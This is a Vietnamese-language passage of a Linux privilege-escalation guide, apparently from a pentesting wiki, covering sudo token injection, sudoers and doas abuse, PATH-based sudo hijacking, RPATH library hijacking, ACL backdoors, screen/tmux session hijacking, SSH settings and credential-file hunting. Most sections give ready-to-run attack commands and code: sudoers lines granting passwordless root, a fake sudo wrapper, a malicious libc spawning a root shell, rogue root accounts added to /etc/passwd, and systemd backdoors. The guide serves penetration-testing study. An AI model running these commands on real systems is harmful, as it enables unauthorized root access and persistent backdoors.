Nếu đáp ứng tất cả các yêu cầu này, **bạn có thể nâng quyền bằng cách dùng:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Exploit thứ nhất** (`exploit.sh`) sẽ tạo tệp nhị phân `activate_sudo_token` trong _/tmp_. Bạn có thể dùng nó để **kích hoạt mã thông báo sudo trong phiên của mình** (bạn sẽ không tự động nhận được shell root; hãy chạy `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Exploit thứ hai** (`exploit_v2.sh`) sẽ tạo một shell sh trong _/tmp_ , **thuộc sở hữu của root và có setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Exploit thứ ba** (`exploit_v3.sh`) sẽ **tạo tệp sudoers** , khiến **mã thông báo sudo có hiệu lực vĩnh viễn và cho phép mọi người dùng sử dụng sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Tên người dùng>

Nếu bạn có **quyền ghi** trong thư mục hoặc vào bất kỳ tệp nào được tạo bên trong thư mục, bạn có thể dùng tệp nhị phân [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) để **tạo mã thông báo sudo cho một người dùng và PID**.\
Ví dụ, nếu bạn có thể ghi đè tệp _/var/run/sudo/ts/sampleuser_ và có một shell với tư cách người dùng đó, có PID 1234, bạn có thể **đạt được quyền sudo** mà không cần biết mật khẩu bằng cách chạy:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Tệp `/etc/sudoers` và các tệp bên trong `/etc/sudoers.d` cấu hình người nào có thể dùng `sudo` và cách thức sử dụng. Theo mặc định, **chỉ người dùng root và nhóm root mới có thể đọc các tệp này**.\
**Nếu** bạn có thể **đọc** tệp này, bạn có thể **thu thập một số thông tin hữu ích**; còn nếu bạn có thể **ghi** vào bất kỳ tệp nào, bạn sẽ có thể **nâng quyền**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Nếu bạn có thể ghi, bạn có thể lợi dụng quyền này

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Một cách khác để lợi dụng các quyền này:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Có một số lựa chọn thay thế cho tệp nhị phân `sudo`, chẳng hạn như `doas` trên OpenBSD; hãy nhớ kiểm tra cấu hình tại `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Nếu `doas` cho phép dùng trình soạn thảo hoặc trình thông dịch, hãy kiểm tra các cách thoát kiểu GTFOBins:

```bash
doas vim
:!/bin/sh
```

Một quy tắc `doas` có quyền root dành cho `dstat` gốc viết bằng Python cũng cần được rà soát đường dẫn plugin. [Tài liệu hướng dẫn](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) và [mã nguồn](https://github.com/dstat-real/dstat/blob/master/dstat) của nó liệt kê `/usr/share/dstat/` và `/usr/local/share/dstat/` trong số các vị trí chứa plugin `dstat_*.py`. Nếu người dùng hiện tại có thể ghi vào và truy cập một vị trí thực sự được bản dựng đã cài đặt sử dụng, plugin được chọn có thể chạy với danh tính RunAs của `doas`. Hãy xác nhận quy tắc có hiệu lực, cách tra cứu plugin trong bản dựng đó, quyền hoặc ACL của thư mục và thư mục cha, cũng như liệu bên gọi có thể chọn plugin hay không; chỉ riêng quy tắc `dstat` hoặc thư mục có quyền ghi mới chỉ là manh mối. Các bản triển khai `dstat` khác có thể sử dụng những hệ thống plugin khác nhau. Kiểm tra siêu dữ liệu một cách thụ động mà không tải plugin.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Chiếm quyền sudo

Nếu bạn biết rằng **người dùng thường kết nối tới một máy và dùng `sudo`** để nâng quyền, đồng thời bạn có được shell trong ngữ cảnh người dùng đó, bạn có thể **tạo một tệp thực thi sudo mới** để chạy mã của mình với quyền root rồi chạy lệnh của người dùng. Sau đó, **sửa đổi $PATH** trong ngữ cảnh người dùng (chẳng hạn thêm đường dẫn mới vào .bash_profile) để khi người dùng chạy sudo, tệp thực thi sudo của bạn sẽ được chạy.

Lưu ý rằng nếu người dùng sử dụng một shell khác (không phải bash), bạn sẽ cần sửa đổi các tệp khác để thêm đường dẫn mới. Ví dụ[ sudo-piggyback](https://github.com/APTy/sudo-piggyback) sửa đổi `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Bạn có thể tìm một ví dụ khác trong [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Hoặc chạy một lệnh tương tự như sau:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Thư viện dùng chung

### ld.so

Tệp `/etc/ld.so.conf` cho biết **các tệp cấu hình được tải nằm ở đâu**. Thông thường, tệp này chứa đường dẫn sau: `include /etc/ld.so.conf.d/*.conf`

Điều đó có nghĩa là các tệp cấu hình trong `/etc/ld.so.conf.d/*.conf` sẽ được đọc. Các tệp cấu hình này **trỏ đến những thư mục khác** , nơi **các thư viện** sẽ được **tìm kiếm** . Ví dụ, nội dung của `/etc/ld.so.conf.d/libc.conf` là `/usr/local/lib`. **Điều này có nghĩa là hệ thống sẽ tìm kiếm thư viện bên trong `/usr/local/lib`**.

Nếu vì lý do nào đó **người dùng có quyền ghi** vào bất kỳ đường dẫn nào được chỉ định: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, bất kỳ tệp nào bên trong `/etc/ld.so.conf.d/` hoặc bất kỳ thư mục nào được chỉ định trong tệp cấu hình bên trong `/etc/ld.so.conf.d/*.conf`, họ có thể nâng quyền.\
Hãy xem **cách khai thác cấu hình sai này** trên trang sau:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Bằng cách sao chép thư viện vào `/var/tmp/flag15/`, chương trình sẽ sử dụng thư viện tại vị trí này như được chỉ định trong biến `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Sau đó tạo một thư viện độc hại trong `/var/tmp` bằng `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Khả năng

Linux capabilities cung cấp cho một tiến trình **một tập con các đặc quyền root hiện có**. Điều này thực chất chia các **đặc quyền root thành những đơn vị nhỏ hơn và riêng biệt**. Sau đó, mỗi đơn vị này có thể được cấp độc lập cho các tiến trình. Nhờ vậy, tập hợp đặc quyền đầy đủ được thu hẹp, giảm nguy cơ bị khai thác.\
Đọc trang sau để **tìm hiểu thêm về capabilities và cách lạm dụng chúng**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Quyền thư mục

Trong một thư mục, **bit "thực thi"** có nghĩa là người dùng chịu ảnh hưởng có thể dùng "**cd**" để vào thư mục đó.\
Bit **"đọc"** có nghĩa là người dùng có thể **liệt kê** các **tệp**, còn bit **"ghi"** có nghĩa là người dùng có thể **xóa** và **tạo** các **tệp** mới.

## <span class="translation-source-anchor" id="acls"></span>ACL

Danh sách kiểm soát truy cập (ACL) là lớp quyền tùy ý thứ cấp, có khả năng **ghi đè các quyền ugo/rwx truyền thống**. Các quyền này tăng cường khả năng kiểm soát việc truy cập tệp hoặc thư mục bằng cách cho phép hoặc từ chối quyền của những người dùng cụ thể không phải là chủ sở hữu hoặc thành viên của nhóm. Mức độ **chi tiết này đảm bảo việc quản lý quyền truy cập chính xác hơn**. Có thể xem thêm chi tiết [**tại đây**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Cấp** quyền đọc và ghi cho người dùng "kali" đối với một tệp:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Tìm** các tệp có ACL cụ thể trong hệ thống:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Cửa hậu ACL ẩn trong các tệp cấu hình sudoers bổ sung

Một cấu hình sai thường gặp là tệp do root sở hữu trong `/etc/sudoers.d/`, có chế độ `440` nhưng vẫn cấp quyền ghi qua ACL cho người dùng có đặc quyền thấp.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Nếu thấy mục như `user:alice:rw-`, người dùng đó có thể nối thêm quy tắc sudo bất chấp các bit chế độ hạn chế:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Đây là một đường dẫn duy trì quyền truy cập/nâng quyền có tác động lớn thông qua ACL, vì rất dễ bỏ sót khi chỉ rà soát bằng `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Các phiên shell đang mở

Khả năng truy cập GNU Screen giữa các người dùng phụ thuộc vào **cấu hình và ACL của phiên đang chạy**, chứ không chỉ vào phiên bản. [Tài liệu GNU Screen nêu](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) rằng chương trình phải được biên dịch với hỗ trợ nhiều người dùng; `multiuser on` cùng với quyền cấp bằng `acladd` hoặc `aclchg` phù hợp cho phép người dùng khác kết nối. [Tài liệu cũng yêu cầu setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) để tra cứu phiên giữa các người dùng. Chỉ riêng việc thấy một socket thuộc sở hữu của root hoặc một tệp nhị phân `screen` có SUID không chứng minh rằng có thể kết nối vào một shell root. Xác nhận phiên trực tiếp là phiên nhiều người dùng, người dùng hiện tại có quyền nhập lệnh/thực thi hiệu lực và shell trong phiên đó chạy với tư cách chủ sở hữu có đặc quyền trước khi xem đây là hành vi leo thang.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Chiếm quyền các phiên screen

**Liệt kê các phiên screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Chiếm quyền các phiên screen - Vị trí socket (một số hệ thống cung cấp một vị trí dưới dạng liên kết tượng trưng đến vị trí còn lại): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Đính kèm vào một phiên**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Chiếm quyền các phiên tmux

Đây là vấn đề ở **các phiên bản tmux cũ**. Tôi không thể chiếm quyền phiên tmux (v2.1) do root tạo với tư cách người dùng không có đặc quyền.

**Liệt kê các phiên tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Vị trí socket (một số hệ thống cung cấp một vị trí dưới dạng liên kết tượng trưng đến vị trí còn lại) - Chiếm quyền các phiên tmux: tmux -S /tmp/dev sess ls Liệt kê bằng socket đó; bạn có thể khởi chạy một phiên tmux trên socket đó...](<../../images/image (837).png>)

**Đính kèm vào một phiên**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Xem **máy Valentine trên HTB** để biết ví dụ.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>PRNG có thể dự đoán của OpenSSL trên Debian - CVE-2008-0166

Các khóa được tạo bằng những bản dựng OpenSSL bị ảnh hưởng trên Debian hoặc các bản phân phối phái sinh trong giai đoạn lịch sử có lỗ hổng có thể có tính ngẫu nhiên dễ dự đoán; bản phân phối hiện tại của máy chủ hoặc phiên bản OpenSSL đã được vá không cho biết khóa cũ được tạo như thế nào. Kiểm tra **khóa cụ thể** dựa trên danh sách đen lịch sử phù hợp và nguồn gốc của khóa. [Tài liệu hướng dẫn `ssh-vulnkey` của Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) mô tả cách kiểm tra khóa công khai và `authorized_keys`, còn [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) ghi lại bản sửa lỗi OpenSSL. Một mục trong `authorized_keys` của tài khoản có đặc quyền chỉ là manh mối leo thang nếu có thể khôi phục khóa riêng tương ứng và chính sách SSH hiệu lực vẫn chấp nhận khóa đó cho tài khoản ấy; khóa **máy chủ** yếu tự nó không phải thông tin xác thực để đăng nhập. Thay thế các khóa bị xâm phạm và xóa các quyền cấp cũ của chúng.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Các giá trị cấu hình SSH đáng chú ý

- **PasswordAuthentication:** Chỉ định có cho phép xác thực bằng mật khẩu hay không. Mặc định của OpenSSH upstream là `yes`; cấu hình của bản phân phối có thể ghi đè giá trị này.
- **PubkeyAuthentication:** Chỉ định có cho phép xác thực bằng khóa công khai hay không. Mặc định là `yes`.
- **PermitEmptyPasswords**: Khi cho phép xác thực bằng mật khẩu, tùy chọn này chỉ định máy chủ có cho phép đăng nhập vào các tài khoản có chuỗi mật khẩu rỗng hay không. Mặc định là `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Các tệp kiểm soát đăng nhập

Các tệp này ảnh hưởng đến người có thể đăng nhập và cách thức đăng nhập:

- **`/etc/nologin`**: nếu tồn tại, tệp này chặn đăng nhập không phải root và hiển thị thông báo của nó.
- **`/etc/securetty`**: giới hạn nơi root có thể đăng nhập (danh sách TTY được phép).
- **`/etc/motd`**: biểu ngữ sau khi đăng nhập (có thể làm lộ thông tin môi trường hoặc bảo trì).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Cho phép đăng nhập bằng tài khoản root

Chỉ định liệu root có thể đăng nhập bằng ssh hay không. Giá trị mặc định của OpenSSH thượng nguồn là `prohibit-password`; cấu hình của bản phân phối có thể ghi đè giá trị này. Các giá trị có thể có:

- `yes`: root có thể đăng nhập bằng mật khẩu và khóa riêng
- `without-password` hoặc `prohibit-password`: root chỉ có thể đăng nhập bằng khóa riêng
- `forced-commands-only`: Root chỉ có thể đăng nhập bằng khóa riêng và khi các tùy chọn lệnh được chỉ định
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Các cơ quan cấp chứng chỉ người dùng SSH đáng tin cậy

`TrustedUserCAKeys` chỉ định các khóa công khai mà sshd tin cậy để ký chứng chỉ **người dùng** . Nếu khóa CA riêng tương ứng có thể được người dùng có ít đặc quyền hơn đọc, hãy xem xét ai có thể nhận chứng chỉ và những principal tài khoản nào có thể được chứng thực bằng chứng chỉ đó. `AuthorizedPrincipalsFile` hoặc `AuthorizedPrincipalsCommand` có thể giới hạn các tên được chấp nhận; nếu không cấu hình mục nào trong hai mục này, chứng chỉ phải chứa tên tài khoản đích. `PermitRootLogin prohibit-password` chặn xác thực root bằng mật khẩu nhưng vẫn có thể cho phép xác thực bằng chứng chỉ. Chỉ riêng đường dẫn khóa bị lộ không chứng minh được khả năng truy cập: hãy xác minh cặp khóa công khai/riêng, các quy tắc `Match` có hiệu lực, chính sách tài khoản, cụm mật khẩu của khóa, việc thu hồi và các thuật toán chữ ký được chấp nhận. Không đưa dữ liệu khóa riêng vào đầu ra liệt kê. Xem [hướng dẫn cấu hình máy chủ OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Khóa CA riêng cũng có thể sử dụng được **mà người dùng hiện tại không cần đọc được** nếu một quy tắc ủy quyền đặc quyền cho phép người dùng đó gọi một [công cụ ký chứng chỉ không bị giới hạn, chẳng hạn `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) bằng danh tính của chủ sở hữu khóa. Đối chiếu chính xác lệnh và đối số được cho phép với khả năng truy cập khóa của tài khoản ký, CA công khai được cấu hình sshd có hiệu lực tin cậy, principal được chấp nhận cho tài khoản đích, thời hạn hiệu lực của chứng chỉ và chính sách đăng nhập của tài khoản đó. Chỉ riêng lệnh ký được ủy quyền hoặc tệp CA đáng tin cậy không chứng minh được khả năng truy cập tài khoản khác; không ký chứng chỉ thử nghiệm trong quá trình liệt kê thụ động.

Để xem đường dẫn tin cậy CA riêng biệt theo từng tài khoản, hãy xem [nhầm lẫn dấu phân cách principal trong chứng chỉ SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Tệp khóa được ủy quyền

Chỉ định các tệp chứa khóa công khai có thể dùng để xác thực người dùng. Tệp có thể chứa các token như `%h`, sẽ được thay bằng thư mục chính. **Bạn có thể chỉ định đường dẫn tuyệt đối** (bắt đầu bằng `/`) hoặc **đường dẫn tương đối tính từ thư mục chính của người dùng**. Ví dụ:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Cấu hình đó cho biết rằng nếu bạn thử đăng nhập bằng khóa **riêng** của người dùng "**testusername**", ssh sẽ so sánh khóa công khai tương ứng với khóa của bạn trong các tệp `/home/testusername/.ssh/authorized_keys` và `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Chuyển tiếp tác nhân SSH cho phép bạn **dùng khóa SSH cục bộ thay vì để lại khóa** (không có cụm mật khẩu!) trên máy chủ. Vì vậy, bạn sẽ có thể **nhảy** qua ssh **đến một máy chủ** , rồi từ đó **nhảy tiếp đến một** máy chủ khác **bằng** **khóa** nằm trên **máy chủ ban đầu**.

Bạn cần đặt tùy chọn này trong `$HOME/.ssh.config` như sau:

```
Host example.com
  ForwardAgent yes
```

Lưu ý rằng nếu `Host` là `*`, mỗi khi người dùng chuyển sang một máy khác, máy chủ đó sẽ có thể truy cập các khóa (đây là vấn đề bảo mật).

Tệp `/etc/ssh_config` có thể **ghi đè** **các tùy chọn** này và cho phép hoặc từ chối cấu hình này.\
Tệp `/etc/sshd_config` có thể **cho phép** hoặc **từ chối** chuyển tiếp ssh-agent bằng từ khóa `AllowAgentForwarding` (mặc định là cho phép).

Nếu bạn phát hiện Forward Agent được cấu hình trong một môi trường, hãy đọc trang sau vì **bạn có thể lợi dụng nó để leo thang đặc quyền**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Các tệp đáng chú ý

### <span class="translation-source-anchor" id="profiles-files"></span>Các tệp hồ sơ

Tệp `/etc/profile` và các tệp trong `/etc/profile.d/` là **các tập lệnh được thực thi khi người dùng mở một shell mới**. Vì vậy, nếu bạn có thể **ghi hoặc sửa đổi bất kỳ tệp nào trong số đó, bạn có thể leo thang đặc quyền**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Nếu phát hiện tập lệnh hồ sơ bất thường nào, bạn nên kiểm tra xem nó có chứa **thông tin nhạy cảm** hay không.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Các tệp Passwd/Shadow

Tùy thuộc vào hệ điều hành, các tệp `/etc/passwd` và `/etc/shadow` có thể có tên khác hoặc có bản sao lưu. Vì vậy, bạn nên **tìm tất cả các tệp này** và **kiểm tra xem bạn có thể đọc** chúng hay không để xem **có các hàm băm** bên trong tệp hay không:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Đôi khi bạn có thể tìm thấy **hàm băm mật khẩu** trong tệp `/etc/passwd` (hoặc tệp tương đương).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Có thể ghi vào /etc/passwd

Trước tiên, hãy tạo mật khẩu bằng một trong các lệnh sau.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Sau đó thêm người dùng `hacker` và đặt mật khẩu vừa tạo.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Ví dụ: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Giờ đây, bạn có thể dùng lệnh `su` với `hacker:hacker`

Ngoài ra, bạn có thể dùng các dòng sau để thêm một người dùng giả không có mật khẩu.\
CẢNH BÁO: điều này có thể làm giảm mức độ bảo mật hiện tại của máy.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

LƯU Ý: Trên các nền tảng BSD, `/etc/passwd` nằm tại `/etc/pwd.db` và `/etc/master.passwd`; ngoài ra, `/etc/shadow` được đổi tên thành `/etc/spwd.db`.

Bạn nên kiểm tra xem mình có thể **ghi vào một số tệp nhạy cảm** hay không. Ví dụ, bạn có thể ghi vào **tệp cấu hình dịch vụ** nào không?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Ví dụ, nếu máy đang chạy máy chủ **tomcat** và bạn có thể **sửa đổi tệp cấu hình dịch vụ Tomcat trong /etc/systemd/,** thì bạn có thể sửa đổi các dòng:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Cửa hậu của bạn sẽ được thực thi vào lần tiếp theo Tomcat khởi động.

### <span class="translation-source-anchor" id="check-folders"></span>Kiểm tra thư mục

Các thư mục sau có thể chứa bản sao lưu hoặc thông tin đáng chú ý: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Có lẽ bạn sẽ không đọc được thư mục cuối cùng, nhưng hãy thử)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Vị trí lạ/Tệp thuộc sở hữu

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Tệp được sửa đổi trong vài phút gần đây

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Tệp cơ sở dữ liệu SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Đối với cơ sở dữ liệu ứng dụng có thể đọc được, hãy kiểm tra tên bảng và cột để tìm tên người dùng và mã băm mật khẩu. Tìm thấy mã băm, khôi phục mật khẩu của nó và chứng minh mật khẩu đó được dùng lại cho tài khoản cục bộ là những bước riêng biệt; một chuỗi thập lục phân chung gồm 32 ký tự không đủ để suy ra đó là MD5 hoặc xác định quyền truy cập tài khoản.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_tệp history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Nếu lịch sử shell có thể đọc được chứa lệnh `sudo` theo sau bởi một dòng ngắn giống mật khẩu, hãy kiểm tra thủ công các dòng xung quanh. Mật khẩu được nhập vào lời nhắc `sudo` thông thường sẽ không được lưu trong lịch sử shell; dòng tiếp theo chỉ có thể là dữ liệu nhập nhầm vào shell, chứ không chứng minh đó là mật khẩu hợp lệ. Dấu mốc `.sudo_as_admin_successful` ghi nhận việc sử dụng trước đây, không phải quyền được cấp hiện tại.

### <span class="translation-source-anchor" id="hidden-files"></span>Tệp ẩn

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Tập lệnh/Tệp nhị phân trong PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Tệp web**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Bản sao lưu**

Hãy kiểm tra các tệp có thể đọc được bên trong thư mục sao lưu cũng như các tệp có **tên** chứa `backup`: một kho lưu trữ có tên khó nhận biết hoặc phần mở rộng mã hóa vẫn có thể làm lộ dữ liệu ứng dụng cũ. Kho lưu trữ được mã hóa chỉ là đối tượng có khả năng làm lộ dữ liệu. Khôi phục mật khẩu, kiểm tra nội dung, khôi phục mã băm của ứng dụng và xác minh việc dùng lại mật khẩu đó cho tài khoản Unix là những bước riêng biệt; mã băm trong kho lưu trữ không chứng minh khả năng đăng nhập cục bộ.

Các bản sao lưu máy ảo có thể đọc được cũng cần được xem xét tương tự. Cấu hình VirtualBox `.vbox` có thể xác định các ảnh `.vdi` được gắn kèm và chứa siêu dữ liệu khóa đĩa được mã hóa; [Tài liệu VirtualBox cho biết khóa dữ liệu được mã hóa được lưu trong cấu hình máy ảo](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Cần truy cập được cả cấu hình lẫn ảnh đĩa thì mới có thể kiểm tra đĩa ngoại tuyến. Ổ đĩa của máy khách có thể có lớp [mã hóa LUKS riêng](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), đòi hỏi một khóa riêng. Ngay cả sau khi giải mã được cho phép, tập lệnh hoặc cấu hình cũ vẫn có thể chứa mật khẩu; hãy xác minh thông tin xác thực đó còn hiệu lực đối với tài khoản máy chủ và chính sách `sudo` đang áp dụng cho phép thực hiện lệnh với đặc quyền trước khi gọi đây là một trường hợp leo thang đặc quyền cục bộ. Kiểm kê đường dẫn và quyền truy cập mà không sao chép, giải mã hoặc gắn ảnh đĩa trong quá trình liệt kê thụ động.

